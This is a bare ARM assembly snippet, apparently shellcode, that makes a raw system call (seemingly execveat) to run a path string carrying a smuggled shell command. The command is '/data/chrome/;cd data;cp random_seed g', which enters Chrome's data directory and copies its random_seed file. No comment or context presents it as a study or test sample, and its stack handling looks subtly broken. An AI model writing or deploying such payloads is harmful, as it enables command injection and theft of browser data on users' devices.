.arm
.syntax unified
.global _start
_start:
    push {r4-r11,lr}
    sub sp, sp, #8
    adr r1, path
    str r1, [sp]
    adr r2, cstr
    str r2, [sp,#4]
    mov r2, #0
    str r2, [sp,#8]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    add sp, sp, #8
    pop {r4-r11,pc}
.balign 4
path:
    .asciz "/data/chrome/;cd data;cp random_seed g"
cstr:
    .asciz "c"
